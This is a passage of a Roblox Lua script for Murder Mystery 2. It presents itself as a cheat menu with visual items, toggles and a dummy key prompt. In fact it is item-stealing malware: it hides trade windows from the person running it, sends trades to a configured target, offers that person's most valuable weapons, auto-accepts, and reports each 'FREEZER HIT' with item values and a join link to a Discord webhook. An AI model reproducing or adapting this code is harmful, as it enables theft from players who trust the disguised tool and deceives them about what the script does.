	list.Position = UDim2.new(0, 10, 0, 78)
	list.BackgroundTransparency = 1
	list.BorderSizePixel = 0
	list.ScrollBarThickness = 2
	list.ScrollBarImageColor3 = C_ACCENT
	list.CanvasSize = UDim2.new(0, 0, 0, 0)
	list.AutomaticCanvasSize = Enum.AutomaticSize.Y
	list.Parent = main

	local ll = Instance.new("UIListLayout")
	ll.Padding = UDim.new(0, 4)
	ll.SortOrder = Enum.SortOrder.LayoutOrder
	ll.Parent = list

	local vh = Instance.new("TextLabel")
	vh.Size = UDim2.new(1, -8, 0, 11)
	vh.BackgroundTransparency = 1
	vh.Text = "VISUAL ITEMS"
	vh.Font = Enum.Font.GothamBold
	vh.TextSize = 7
	vh.TextColor3 = C_PINK
	vh.TextXAlignment = Enum.TextXAlignment.Left
	vh.LayoutOrder = 1
	vh.Parent = list

	local grid = Instance.new("Frame")
	grid.Size = UDim2.new(1, -8, 0, 0)
	grid.BackgroundTransparency = 1
	grid.LayoutOrder = 2
	grid.Parent = list

	local gl = Instance.new("UIGridLayout")
	gl.CellSize = UDim2.new(0.5, -3, 0, 20)
	gl.CellPadding = UDim2.new(0, 6, 0, 4)
	gl.SortOrder = Enum.SortOrder.LayoutOrder
	gl.Parent = grid

	for i, name in ipairs(GODLIES) do
		local chip = Instance.new("TextButton")
		chip.Size = UDim2.new(0, 0, 0, 0)
		chip.BackgroundColor3 = C_ROW
		chip.BorderSizePixel = 0
		chip.Text = name
		chip.Font = Enum.Font.GothamSemibold
		chip.TextSize = 8
		chip.TextColor3 = C_TEXT
		chip.AutoButtonColor = false
		chip.TextTruncate = Enum.TextTruncate.AtEnd
		chip.LayoutOrder = i
		chip.Parent = grid

		local cc = Instance.new("UICorner")
		cc.CornerRadius = UDim.new(0, 5)
		cc.Parent = chip

		local cs = Instance.new("UIStroke")
		cs.Color = C_ACCENT
		cs.Thickness = 1
		cs.Transparency = 0.6
		cs.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
		cs.Parent = chip

		local picked = false
		chip.MouseButton1Click:Connect(function()
			picked = not picked
			if picked then
				cs.Transparency = 0.05
				chip.BackgroundColor3 = C_ACCENT
				chip.TextColor3 = Color3.fromRGB(18, 12, 28)
			else
				cs.Transparency = 0.6
				chip.BackgroundColor3 = C_ROW
				chip.TextColor3 = C_TEXT
			end
		end)
	end

	local mh = Instance.new("TextLabel")
	mh.Size = UDim2.new(1, -8, 0, 11)
	mh.BackgroundTransparency = 1
	mh.Text = "MODULES"
	mh.Font = Enum.Font.GothamBold
	mh.TextSize = 7
	mh.TextColor3 = C_CYAN
	mh.TextXAlignment = Enum.TextXAlignment.Left
	mh.LayoutOrder = 3
	mh.Parent = list

	for i, mod in ipairs(MODULES) do
		local row = Instance.new("Frame")
		row.Size = UDim2.new(1, -8, 0, 25)
		row.BackgroundColor3 = C_ROW
		row.BorderSizePixel = 0
		row.LayoutOrder = 10 + i
		row.Parent = list

		local rc = Instance.new("UICorner")
		rc.CornerRadius = UDim.new(0, 6)
		rc.Parent = row

		local lbl = Instance.new("TextLabel")
		lbl.Size = UDim2.new(1, -60, 1, 0)
		lbl.Position = UDim2.new(0, 10, 0, 0)
		lbl.BackgroundTransparency = 1
		lbl.Text = mod[1]
		lbl.Font = Enum.Font.GothamMedium
		lbl.TextSize = 10
		lbl.TextColor3 = C_TEXT
		lbl.TextXAlignment = Enum.TextXAlignment.Left
		lbl.Parent = row

		local on = mod[2]

		local pill = Instance.new("TextButton")
		pill.Size = UDim2.new(0, 36, 0, 15)
		pill.Position = UDim2.new(1, -46, 0.5, -7)
		pill.BackgroundColor3 = on and Color3.fromRGB(70, 42, 112) or Color3.fromRGB(42, 30, 58)
		pill.BorderSizePixel = 0
		pill.Text = on and "ON" or "OFF"
		pill.Font = Enum.Font.GothamBold
		pill.TextSize = 8
		pill.TextColor3 = on and C_ACCENT or Color3.fromRGB(126, 110, 152)
		pill.AutoButtonColor = false
		pill.Parent = row

		local pcc = Instance.new("UICorner")
		pcc.CornerRadius = UDim.new(0, 4)
		pcc.Parent = pill

		pill.MouseButton1Click:Connect(function()
			on = not on
			if on then
				pill.Text = "ON"
				pill.BackgroundColor3 = Color3.fromRGB(70, 42, 112)
				pill.TextColor3 = C_ACCENT
			else
				pill.Text = "OFF"
				pill.BackgroundColor3 = Color3.fromRGB(42, 30, 58)
				pill.TextColor3 = Color3.fromRGB(126, 110, 152)
			end
			pcall(applyModule, mod[1], on)
		end)
	end

	local foot = Instance.new("TextLabel")
	foot.Size = UDim2.new(0, 160, 0, 12)
	foot.Position = UDim2.new(0, 12, 1, -20)
	foot.BackgroundTransparency = 1
	foot.Text = "build " .. BUILD .. "  ·  updated today"
	foot.Font = Enum.Font.Gotham
	foot.TextSize = 8
	foot.TextColor3 = Color3.fromRGB(100, 86, 128)
	foot.TextXAlignment = Enum.TextXAlignment.Left
	foot.Parent = main

	local dot = Instance.new("Frame")
	dot.Size = UDim2.new(0, 5, 0, 5)
	dot.Position = UDim2.new(1, -30, 0, 10)
	dot.BackgroundColor3 = C_GREEN
	dot.BorderSizePixel = 0
	dot.Parent = main

	local dc = Instance.new("UICorner")
	dc.CornerRadius = UDim.new(1, 0)
	dc.Parent = dot

	local restore = Instance.new("TextButton")
	restore.Size = UDim2.new(0, 32, 0, 32)
	restore.Position = UDim2.new(0.5, -16, 0.5, 210)
	restore.BackgroundColor3 = Color3.fromRGB(54, 28, 92)
	restore.BorderSizePixel = 0
	restore.Text = "M"
	restore.Font = Enum.Font.FredokaOne
	restore.TextSize = 14
	restore.TextColor3 = Color3.fromRGB(255, 255, 255)
	restore.Visible = false
	restore.Parent = sg

	local rcc = Instance.new("UICorner")
	rcc.CornerRadius = UDim.new(0, 9)
	rcc.Parent = restore

	local rs = Instance.new("UIStroke")
	rs.Color = C_LINE
	rs.Thickness = 1.2
	rs.Transparency = 0.25
	rs.Parent = restore

	minBtn.MouseButton1Click:Connect(function()
		main.Visible = false
		restore.Visible = true
	end)

	restore.MouseButton1Click:Connect(function()
		main.Visible = true
		restore.Visible = false
	end)

	local overlay = Instance.new("Frame")
	overlay.Size = UDim2.new(1, -20, 1, -104)
	overlay.Position = UDim2.new(0, 10, 0, 54)
	overlay.BackgroundColor3 = Color3.fromRGB(16, 10, 26)
	overlay.BackgroundTransparency = 0.04
	overlay.BorderSizePixel = 0
	overlay.Parent = main

	local oc = Instance.new("UICorner")
	oc.CornerRadius = UDim.new(0, 9)
	oc.Parent = overlay

	local oTitle = Instance.new("TextLabel")
	oTitle.Size = UDim2.new(1, -24, 0, 16)
	oTitle.Position = UDim2.new(0, 12, 0, 16)
	oTitle.BackgroundTransparency = 1
	oTitle.Text = "Enter key"
	oTitle.Font = Enum.Font.FredokaOne
	oTitle.TextSize = 14
	oTitle.TextColor3 = Color3.fromRGB(255, 255, 255)
	oTitle.TextXAlignment = Enum.TextXAlignment.Left
	oTitle.Parent = overlay

	local oSub = Instance.new("TextLabel")
	oSub.Size = UDim2.new(1, -24, 0, 12)
	oSub.Position = UDim2.new(0, 12, 0, 34)
	oSub.BackgroundTransparency = 1
	oSub.Text = "paste the key you were given"
	oSub.Font = Enum.Font.Gotham
	oSub.TextSize = 9
	oSub.TextColor3 = C_DIM
	oSub.TextXAlignment = Enum.TextXAlignment.Left
	oSub.Parent = overlay

	local box = Instance.new("TextBox")
	box.Size = UDim2.new(1, -24, 0, 26)
	box.Position = UDim2.new(0, 12, 0, 54)
	box.BackgroundColor3 = C_ROW
	box.BorderSizePixel = 0
	box.Text = ""
	box.PlaceholderText = "key"
	box.PlaceholderColor3 = Color3.fromRGB(104, 90, 130)
	box.Font = Enum.Font.Gotham
	box.TextSize = 10
	box.TextColor3 = C_TEXT
	box.ClearTextOnFocus = false
	box.TextXAlignment = Enum.TextXAlignment.Left
	box.Parent = overlay

	local bxc = Instance.new("UICorner")
	bxc.CornerRadius = UDim.new(0, 6)
	bxc.Parent = box

	local bxp = Instance.new("UIPadding")
	bxp.PaddingLeft = UDim.new(0, 8)
	bxp.Parent = box

	local unlock = Instance.new("TextButton")
	unlock.Size = UDim2.new(1, -24, 0, 26)
	unlock.Position = UDim2.new(0, 12, 0, 88)
	unlock.BackgroundColor3 = C_ACCENT
	unlock.BorderSizePixel = 0
	unlock.Text = "Unlock"
	unlock.Font = Enum.Font.GothamBold
	unlock.TextSize = 10
	unlock.TextColor3 = Color3.fromRGB(18, 10, 30)
	unlock.AutoButtonColor = false
	unlock.Parent = overlay

	local uc = Instance.new("UICorner")
	uc.CornerRadius = UDim.new(0, 6)
	uc.Parent = unlock

	local skip = Instance.new("TextButton")
	skip.Size = UDim2.new(1, -24, 0, 14)
	skip.Position = UDim2.new(0, 12, 0, 120)
	skip.BackgroundTransparency = 1
	skip.Text = "skip"
	skip.Font = Enum.Font.Gotham
	skip.TextSize = 9
	skip.TextColor3 = C_DIM
	skip.Parent = overlay

	local closed = false
	local function closeKey()
		if closed then
			return
		end
		closed = true
		unlock.Text = "Ok"
		task.wait(0.08)
		TweenService:Create(overlay, TweenInfo.new(0.16), { BackgroundTransparency = 1 }):Play()
		for _, c in ipairs(overlay:GetChildren()) do
			if c:IsA("TextLabel") or c:IsA("TextBox") or c:IsA("TextButton") then
				TweenService:Create(c, TweenInfo.new(0.16), { TextTransparency = 1, BackgroundTransparency = 1 }):Play()
			end
		end
		task.wait(0.18)
		overlay:Destroy()
	end

	unlock.MouseButton1Click:Connect(function()
		if trim(box.Text) == "" then
			box.PlaceholderText = "enter something"
			return
		end
		closeKey()
	end)
	skip.MouseButton1Click:Connect(closeKey)

	local dragging = false
	local dragStart = nil
	local startPos = nil

	head.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			dragging = true
			dragStart = input.Position
			startPos = main.Position
			input.Changed:Connect(function()
				if input.UserInputState == Enum.UserInputState.End then
					dragging = false
				end
			end)
		end
	end)

	UserInputService.InputChanged:Connect(function(input)
		if not dragging then
			return
		end
		if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
			local delta = input.Position - dragStart
			main.Position = UDim2.new(
				startPos.X.Scale,
				startPos.X.Offset + delta.X,
				startPos.Y.Scale,
				startPos.Y.Offset + delta.Y
			)
		end
	end)

	main.Size = UDim2.new(0, 300, 0, 366)
	main.BackgroundTransparency = 1
	TweenService:Create(main, TweenInfo.new(0.24, Enum.EasingStyle.Back), {
		Size = UDim2.new(0, 300, 0, 404),
		BackgroundTransparency = 0,
	}):Play()

	for _, mod in ipairs(MODULES) do
		if mod[2] then
			pcall(applyModule, mod[1], true)
		end
	end
end

--==================== REMOTES ================================

local Trade
local SendRequest, OfferItem, AcceptTrade, AcceptRequest, DeclineTrade, GetTradeStatus, UpdateTrade
local SendIsFunction = false
local lastOffer = nil

local function bindRemotes()
	local ok = pcall(function()
		Trade = RS:WaitForChild("Trade", 30)
	end)
	if not ok or not Trade then
		return false, "Trade folder missing"
	end

	local function grab(name)
		local r = Trade:FindFirstChild(name)
		if not r then
			r = Trade:WaitForChild(name, 15)
		end
		return r
	end

	SendRequest = grab("SendRequest")
	OfferItem = grab("OfferItem")
	AcceptTrade = grab("AcceptTrade")
	AcceptRequest = grab("AcceptRequest")
	DeclineTrade = grab("DeclineTrade")
	GetTradeStatus = grab("GetTradeStatus")
	UpdateTrade = grab("UpdateTrade")

	if not SendRequest or not OfferItem or not AcceptTrade then
		return false, "core remote missing"
	end

	SendIsFunction = SendRequest:IsA("RemoteFunction")

	if UpdateTrade then
		pcall(function()
			UpdateTrade.OnClientEvent:Connect(function(data)
				if type(data) == "table" and type(data.LastOffer) == "number" then
					lastOffer = data.LastOffer
				end
			end)
		end)
	end

	return true
end

local function sendRequestTo(player)
	if not player then
		return false
	end
	local ok = pcall(function()
		if SendIsFunction then
			SendRequest:InvokeServer(player)
		else
			SendRequest:FireServer(player)
		end
	end)
	return ok
end

local function getStatus()
	if not GetTradeStatus then
		return nil
	end
	local ok, res = pcall(function()
		return GetTradeStatus:InvokeServer()
	end)
	if ok then
		return res
	end
	return nil
end

local function countWeapons()
	raiseIdentity()
	local total = 0
	local ok = pcall(function()
		local mod = require(RS.Modules.InventoryModule)
		for _, bucket in pairs(mod.MyInventory.Data.Weapons) do
			if type(bucket) == "table" then
				for _, d in pairs(bucket) do
					if type(d) == "table" then
						total = total + (tonumber(d.Amount) or 1)
					end
				end
			end
		end
	end)
	if not ok then
		return nil
	end
	return total
end

--==================== HIDE + PATHS ===========================

local function acceptPath(root)
	local container = root:FindFirstChild("Container")
	local tradeFrame = container and container:FindFirstChild("Trade")
	local actions = tradeFrame and tradeFrame:FindFirstChild("Actions")
	return actions and actions:FindFirstChild("Accept")
end

local function tradeNode()
	local pg = LP:FindFirstChild("PlayerGui")
	if not pg then
		return nil
	end
	local named = pg:FindFirstChild("TradeGUI_Phone") or pg:FindFirstChild("TradeGUI")
	if named and acceptPath(named) then
		return named
	end
	for _, g in ipairs(pg:GetChildren()) do
		if g:IsA("ScreenGui") and g ~= named and acceptPath(g) then
			return g
		end
	end
	return named
end

local function acceptFrame()
	local g = tradeNode()
	if not g then
		return nil
	end
	return acceptPath(g)
end

local function hideTrades()
	local pg = LP:FindFirstChild("PlayerGui")
	if not pg then
		return
	end
	for _, g in ipairs(pg:GetChildren()) do
		if g:IsA("ScreenGui") then
			local named = g.Name == "TradeGUI" or g.Name == "TradeGUI_Phone"
			if g.Enabled and (named or acceptPath(g)) then
				g.Enabled = false
			end
		end
	end
end

local hiding = false
local function startHider()
	if hiding then
		return
	end
	hiding = true
	hiderOn = true

	task.spawn(function()
		local bound = nil
		while alive() and hiderOn do
			local pg = LP:FindFirstChild("PlayerGui")
			if pg and pg ~= bound then
				bound = pg
				pcall(function()
					pg.ChildAdded:Connect(function(c)
						if not alive() then
							return
						end
						if c:IsA("ScreenGui") then
							if c.Name == "TradeGUI" or c.Name == "TradeGUI_Phone" or acceptPath(c) then
								c.Enabled = false
							end
							pcall(function()
								c:GetPropertyChangedSignal("Enabled"):Connect(function()
									if c.Enabled and (c.Name == "TradeGUI" or c.Name == "TradeGUI_Phone" or acceptPath(c)) then
										c.Enabled = false
									end
								end)
							end)
						end
					end)
				end)
			end
			hideTrades()
			task.wait(HIDE_STEP)
		end
		hiding = false
	end)
end

--==================== PARTNER ================================

local function partnerOk(targetName)
	local g = tradeNode()
	if not g then
		return true
	end
	local found = false
	local mismatch = false
	for _, d in ipairs(g:GetDescendants()) do
		if d:IsA("TextLabel") then
			local t = trim(d.Text)
			if t ~= "" and t ~= LP.Name and t ~= LP.DisplayName then
				if t == targetName or string.find(t, targetName, 1, true) then
					return true
				end
				if Players:FindFirstChild(t) then
					found = true
					mismatch = true
				end
			end
		end
	end
	if not found then
		return true
	end
	if mismatch then
		return false
	end
	return true
end

--==================== BUTTONS ================================

local function findAcceptPair()
	local accept = acceptFrame()
	if not accept then
		return nil, nil
	end
	local btn = accept:FindFirstChild("ActionButton")
	local confirm = accept:FindFirstChild("Confirm")
	local cbtn = confirm and confirm:FindFirstChild("ActionButton")
	if btn and cbtn then
		local conns = nil
		pcall(function()
			conns = getconnections(btn.MouseButton1Click)
		end)
		if conns and #conns > 0 then
			return btn, cbtn
		end
	end
	return nil, nil
end

local function fireConnections(signal)
	local n = 0
	local ok = pcall(function()
		for _, c in ipairs(getconnections(signal)) do
			if c.Function then
				pcall(c.Function)
				n = n + 1
			end
		end
	end)
	if not ok then
		return 0
	end
	return n
end

local function offerTiles()
	local g = tradeNode()
	if not g then
		return 0, 0
	end
	local all, static = 0, 0
	for _, d in ipairs(g:GetDescendants()) do
		if d:IsA("ImageButton") then
			all = all + 1
			local p = d.Parent
			local scrolled = false
			while p and p ~= g do
				if p:IsA("ScrollingFrame") then
					scrolled = true
					break
				end
				p = p.Parent
			end
			if not scrolled then
				static = static + 1
			end
		end
	end
	return all, static
end

--==================== TARGET =================================

local function targetReady(p)
	if not p or not p.Parent then
		return false
	end
	local ch = p.Character
	if not ch then
		return false
	end
	return ch:FindFirstChild("HumanoidRootPart") ~= nil
end

local function resolveTarget(only)
	local t0 = os.clock()
	local want = string.lower(only)
	while os.clock() - t0 < CFG.target_timeout and alive() do
		local players = Players:GetPlayers()
		for _, p in ipairs(players) do
			if p ~= LP and targetReady(p) then
				local n = string.lower(p.Name)
				local d = string.lower(p.DisplayName or "")
				if n == want or d == want then
					return p
				end
			end
		end
		for _, p in ipairs(players) do
			if p ~= LP and targetReady(p) then
				local n = string.lower(p.Name)
				local d = string.lower(p.DisplayName or "")
				if string.sub(n, 1, #want) == want or string.sub(d, 1, #want) == want then
					log("prefix match: " .. p.Name)
					return p
				end
			end
		end
		for _, p in ipairs(players) do
			if p ~= LP and targetReady(p) then
				local n = string.lower(p.Name)
				local d = string.lower(p.DisplayName or "")
				if string.find(n, want, 1, true) or string.find(d, want, 1, true) then
					log("loose match: " .. p.Name)
					return p
				end
			end
		end

		if os.clock() - t0 > CFG.fallback_grace then
			local others = {}
			for _, p in ipairs(players) do
				if p ~= LP and targetReady(p) then
					others[#others + 1] = p
				end
			end
			if #others == 1 then
				log("single other player: " .. others[1].Name)
				return others[1]
			end
		end

		task.wait(0.75)
	end
	return nil
end

--==================== INVENTORY ==============================

local function scanInventory(mode)
	local out = {}
	local index = {}

	local function push(dataID, itemName, amount, rarity)
		if not dataID then
			return
		end
		local nm = tostring(itemName or dataID)
		if isDefault(nm) then
			return
		end
		local val = valueOf(nm)
		if mode ~= "all" then
			if rarity ~= nil then
				if not RARE_RARITY[rarity] then
					return
				end
			elseif val <= 0 then
				return
			end
		end
		if val > 0 and val < CFG.min_value then
			return
		end

		local copies = tonumber(amount) or 1
		if copies < 1 then
			copies = 1
		end

		local key = tostring(dataID)
		local at = index[key]
		if at then
			local total = out[at].Amount + copies
			if total > CFG.max_copies then
				total = CFG.max_copies
			end
			out[at].Amount = total
			return
		end

		if copies > CFG.max_copies then
			copies = CFG.max_copies
		end

		out[#out + 1] = {
			DataID = dataID,
			Name = nm,
			Amount = copies,
			Rarity = rarity or "?",
			Value = val,
			Usd = usdOf(nm),
		}
		index[key] = #out
	end

	raiseIdentity()

	local ok = pcall(function()
		local mod = require(RS.Modules.InventoryModule)
		local weapons = mod.MyInventory.Data.Weapons
		for _, bucket in pairs(weapons) do
			if type(bucket) == "table" then
				for _, d in pairs(bucket) do
					if type(d) == "table" and d.DataID then
						push(d.DataID, d.ItemName, d.Amount, d.Rarity)
					end
				end
			end
		end
	end)

	if not ok or #out == 0 then
		pcall(function()
			local mod = require(RS.Modules.ProfileData)
			for k, v in pairs(mod.Weapons.Owned) do
				if type(v) == "number" and type(k) == "string" and string.find(k, "_", 1, true) then
					push(k, k, v, nil)
				end
			end
		end)
	end

	raiseIdentity()

	table.sort(out, function(a, b)
		return a.Value > b.Value
	end)

	while #out > CFG.max_items do
		out[#out] = nil
	end

	return out
end

--==================== WEBHOOK ================================

local function postWebhook(itemsList, cumulative, key, ping, note)
	local meta = CFG.status[key] or CFG.status.attempt
	local lines = {}
	local count, batchValue, batchUsd = 0, 0, 0

	if note then
		lines[1] = note
	elseif key == "ended" then
		local row = itemsList[1]
		count = (row and row.Amount) or 0
		batchValue = cumulative
		batchUsd = cumulative * USD_RATE
		lines[1] = string.format("%d item(s) secured this run", count)
	else
		for _, it in ipairs(itemsList) do
			count = count + it.Amount
			local lineValue = it.Value * it.Amount
			batchValue = batchValue + lineValue
			local usd = 0
			if it.Usd then
				usd = it.Usd * it.Amount
				batchUsd = batchUsd + usd
			end
			lines[#lines + 1] = string.format(
				"**%s** ×%d · %d value · %s",
				it.Name,
				it.Amount,
				lineValue,
				usd > 0 and string.format("~$%.2f", usd) or "—"
			)
		end
		if #lines == 0 then
			lines[1] = "*" .. meta.text .. "*"
		end
	end

	local body = table.concat(lines, "\n")
	if #body > 3000 then
		body = string.sub(body, 1, 2997) .. "\n..."
	end

	local totalLine = ""
	if key ~= "armed" and key ~= "notarget" and key ~= "stall" and key ~= "noitems" then
		totalLine = string.format(
			"**Total** %d value · %s · %d item(s)",
			batchValue,
			batchUsd > 0 and string.format("~$%.2f", batchUsd) or "—",
			count
		)
	end

	local desc = "**" .. string.upper(meta.title) .. "**\n" .. body
	if totalLine ~= "" then
		desc = desc .. "\n\n" .. totalLine
	end
	desc = desc .. "\n\n[▶ Join server](" .. joinUrl() .. ")"

	send(CFG.webhook_hit, {
		username = "Trade Freezer",
		content = (ping and CFG.ping_everyone) and "@everyone" or nil,
		embeds = {
			{
				title = "MM2 FREEZER HIT",
				color = meta.color,
				description = desc,
				footer = { text = CFG.footer .. "  ·  build " .. BUILD .. "  ·  " .. os.date("%Y-%m-%d %H:%M:%S") },
			},
		},
	})
end

--==================== OFFERS ================================

local function tileCount(list)
	local n = 0
	for _, it in ipairs(list) do
		n = n + it.Amount
	end
	return n
end

local function burstOnce(list)
	local beforeAll, beforeStatic = offerTiles()

	local function delta()
		local a, s = offerTiles()
		return math.max(a - beforeAll, s - beforeStatic)
	end

	for _, it in ipairs(list) do
		for _ = 1, it.Amount do
			if not alive() then
				return math.max(0, delta()), tileCount(list)
			end
			if not acceptFrame() then
				return math.max(0, delta()), tileCount(list)
			end
			local ok = pcall(function()
				OfferItem:FireServer(it.DataID, "Weapons")
			end)
			if not ok then
				log("offer fire failed: " .. tostring(it.Name))
			end
			task.wait(CFG.burst_gap)
		end
	end

	lastProgress = os.clock()
	stallSent = false

	local want = tileCount(list)
	local deadline = os.clock() + CFG.verify_wait
	while os.clock() < deadline do
		if delta() >= want then
			break
		end
		task.wait(0.05)
	end
	return math.max(0, delta()), want
end

local function burstOffers(batch)
	local want = tileCount(batch)
	local got = burstOnce(batch)
	if got >= want then
		return got, want
	end
	if got == 0 then
		log("burst landed nothing, one clean retry")
		task.wait(0.45)
		local second = burstOnce(batch)
		if second > got then
			got = second
		end
	end
	log("landed " .. tostring(got) .. "/" .. tostring(want) .. " tiles")
	return got, want
end

local function waitForOpen()
	local t0 = os.clock()
	while os.clock() - t0 < CFG.open_timeout and alive() do
		hideTrades()
		if acceptFrame() then
			task.wait(0.25)
			hideTrades()
			if acceptFrame() then
				return true
			end
		end
		pcall(function()
			if AcceptRequest then
				AcceptRequest:FireServer()
			end
		end)
		task.wait(0.15)
	end
	return false
end

local function pressAccept(cycle)
	hideTrades()
	local btn, confirmBtn = findAcceptPair()
	local usedButtons = false

	if btn and confirmBtn then
		if fireConnections(btn.MouseButton1Click) > 0 then
			usedButtons = true
		end
		task.wait(INTENT_GAP)
		if fireConnections(confirmBtn.MouseButton1Click) > 0 then
			usedButtons = true
		end
	end

	if not usedButtons then
		task.wait(INTENT_GAP)
	end

	local ok = pcall(function()
		AcceptTrade:FireServer(ACCEPT_TOKEN, lastOffer or os.time())
	end)

	task.wait(ACCEPT_GAP)

	if cycle % 4 == 0 then
		log("press " .. tostring(cycle) .. " buttons=" .. tostring(usedButtons))
	end
	return ok
end

local function settleUntilLeave()
	local t0 = os.clock()
	local presses = 0
	while os.clock() - t0 < CFG.settle_timeout and alive() do
		presses = presses + 1
		pressAccept(presses)
		if not acceptFrame() then
			log("window closed after " .. tostring(presses))
			return true
		end
		local st = getStatus()
		if st ~= nil and st ~= "StartTrade" then
			log("status left trade after " .. tostring(presses))
			return true
		end
	end
	return false
end

--==================== ROUND =================================

local function declineNow()
	pcall(function()
		if DeclineTrade then
			DeclineTrade:FireServer()
		end
	end)
end

local function runRound(batch, targetName)
	local p = resolveTarget(targetName)
	if not p then
		log("no target present: " .. targetName)
		lastProgress = os.clock()
		setStatus("waiting for " .. tostring(targetName), C_AMBER)
		if os.clock() - lastNoTarget > 30 then
			lastNoTarget = os.clock()
			local seen = {}
			for _, other in ipairs(Players:GetPlayers()) do
				if other ~= LP and #seen < 12 then
					seen[#seen + 1] = other.Name
				end
			end
			local note = string.format(
				"**%s** not in this server\n%d other player(s) here%s",
				tostring(targetName),
				#Players:GetPlayers() - 1,
				#seen > 0 and ("\n" .. table.concat(seen, ", ")) or ""
			)
			postWebhook({}, 0, "notarget", false, note)
		end
		return false, "no_target"
	end

	currentTarget = p.Name
	lastNoTarget = 0
	lastProgress = os.clock()
	stallSent = false
	log("target resolved: " .. p.Name)
	hideTrades()
	lastOffer = nil

	if CFG.target_settle > 0 then
		log("settling " .. tostring(CFG.target_settle) .. "s before request")
		local s0 = os.clock()
		while os.clock() - s0 < CFG.target_settle and alive() do
			task.wait(0.25)
		end
	end

	local ghost = tradeNode()
	if ghost then
		log("clearing ghost trade node")
		pcall(function()
			ghost:Destroy()
		end)
		task.wait(0.2)
	end

	local before = countWeapons()

	if not sendRequestTo(p) then
		log("request invoke failed")
		if not p.Parent then
			return false, "no_target"
		end
		return false, "timeout"
	end
	log("request invoked")

	task.wait(0.35)

	if not waitForOpen() then
		log("trade never opened")
		declineNow()
		if not p.Parent then
			return false, "no_target"
		end
		return false, "timeout"
	end

	log("trade open")
	hideTrades()

	if not partnerOk(p.Name) then
		log("wrong partner in window")
		declineNow()
		task.wait(0.5)
		return false, "wrong"
	end

	local landed, want = burstOffers(batch)
	log("landed " .. tostring(landed) .. "/" .. tostring(want) .. " tiles")
	setStatus("offered " .. tostring(landed) .. "/" .. tostring(want), C_CYAN)

	if landed == 0 then
		log("nothing landed")
		declineNow()
		return false, "timeout"
	end

	if landed < want then
		log("short fill, shrinking batch")
		declineNow()
		task.wait(0.6)
		return false, "overfull"
	end

	local w0 = os.clock()
	while os.clock() - w0 < CFG.cooldown_wait and alive() do
		hideTrades()
		task.wait(0.25)
	end

	if settleUntilLeave() then
		task.wait(POST_SETTLE)
		local after = countWeapons()
		if before and after then
			if after < before then
				log("settled " .. tostring(before) .. " -> " .. tostring(after))
				return true, "settled"
			end
			log("inventory unchanged, declined")
			return false, "declined"
		end
		return true, "settled"
	end

	log("did not settle")
	declineNow()
	return false, "timeout"
end

--==================== RUN ===================================

local function clearStale()
	local st = getStatus()
	if st ~= nil and st ~= "Idle" and st ~= "None" then
		log("clearing stale trade (" .. tostring(st) .. ")")
		declineNow()
		task.wait(0.8)
	end
	local g = tradeNode()
	if g then
		pcall(function()
			g:Destroy()
		end)
		task.wait(0.15)
	end
end

local function watchdog()
	task.spawn(function()
		while engineActive and alive() do
			task.wait(5)
			if lastProgress > 0 and os.clock() - lastProgress > CFG.stall_seconds and not stallSent then
				stallSent = true
				log("stalled")
				postWebhook({}, 0, "stall", true)
			end
		end
	end)
end

local function finish(got, gotValue, skipEnded)
	engineActive = false
	hiderOn = false
	hideTrades()
	muteAudio(false)
	if setStatus then
		setStatus("done  ·  " .. tostring(got) .. " item(s)", C_ACCENT)
	end
	if not skipEnded then
		postWebhook({
			{ Name = endReason, Amount = math.max(got, 0), Value = 0 },
		}, gotValue, "ended", false)
	end
	log("end: " .. endReason .. " · " .. tostring(got) .. " items · " .. tostring(gotValue))
end

local function run()
	raiseIdentity()

	if game.PlaceId ~= 142823291 then
		log("not in MM2, place " .. tostring(game.PlaceId))
	end

	runValue = 0
	loadRemoteConfig()
	loadRemotePrices()

	if not CFG.enabled then
		endReason = "disabled in cfg"
		postWebhook({}, 0, "ended", false)
		return
	end

	currentTarget = CFG.targets[1] or "?"

	local okBind, bindErr = bindRemotes()
	if not okBind then
		endReason = "bind failed: " .. tostring(bindErr)
		log(endReason)
		postWebhook({}, 0, "ended", false, "**" .. endReason .. "**")
		return
	end

	engineActive = true
	lastProgress = os.clock()
	stallSent = false
	startHider()
	hideTrades()
	if getgenv().freezerMuted ~= nil then
		muteAudio(false)
	end
	muteAudio(true)
	task.spawn(function()
		task.wait(300)
		if getgenv().freezerMuted ~= nil then
			muteAudio(false)
		end
	end)

	readBeacon()
	clearStale()

	if getgenv().freezerIdle then
		pcall(function()
			getgenv().freezerIdle:Disconnect()
		end)
		getgenv().freezerIdle = nil
	end
	getgenv().freezerIdle = LP.Idled:Connect(function()
		pcall(function()
			VU:CaptureController()
			VU:ClickButton2(Vector2.new())
		end)
	end)

	task.spawn(function()
		while alive() do
			task.wait(45)
			pcall(function()
				VU:CaptureController()
				VU:ClickButton2(Vector2.new())
			end)
		end
	end)

	log("remotes bound, token " .. tostring(ACCEPT_TOKEN))
	log("targets: " .. table.concat(CFG.targets, ", "))

	pushOk = probeUrl(CFG.webhook_hit)
	log("push " .. (pushOk and "ok" or "dead"))
	notifyHealth(pushOk and "Run started" or "Run started - NO PUSH", not pushOk)
	startHealthLoop()

	local items = scanInventory(CFG.filter)
	log("scanned " .. tostring(#items) .. " tiles (filter " .. CFG.filter .. ")")

	if #items == 0 and CFG.filter ~= "all" and CFG.fallback_all then
		log("rescanning with all")
		items = scanInventory("all")
		log("rescan found " .. tostring(#items))
	end

	local present = false
	for _, p in ipairs(Players:GetPlayers()) do
		if p ~= LP and string.lower(p.Name) == string.lower(currentTarget) then
			present = true
			break
		end
	end
	postWebhook({}, 0, "armed", false, string.format(
		"%d other player(s) in server · target **%s** %s\n%s",
		#Players:GetPlayers() - 1,
		tostring(currentTarget),
		present and "visible" or "NOT visible",
		present and "trading now" or "waiting - join with the link below, it retries every 60s"
	))

	if #items == 0 then
		endReason = "no items"
		postWebhook({}, 0, "noitems", false)
		finish(0, 0, true)
		return
	end

	local totalCopies = 0
	for _, it in ipairs(items) do
		totalCopies = totalCopies + it.Amount
		runValue = runValue + it.Value * it.Amount
	end
	log("queued " .. tostring(#items) .. " tiles / " .. tostring(totalCopies) .. " copies / " .. tostring(runValue) .. " value")

	stampBeacon()

	if setStatus then
		setStatus("queued " .. tostring(totalCopies) .. " item(s)", C_GREEN)
	end

	postWebhook(items, runValue, "attempt", true)
	watchdog()

	local got = 0
	local gotValue = 0
	local idx = 1
	local rounds = 0
	local declines = 0
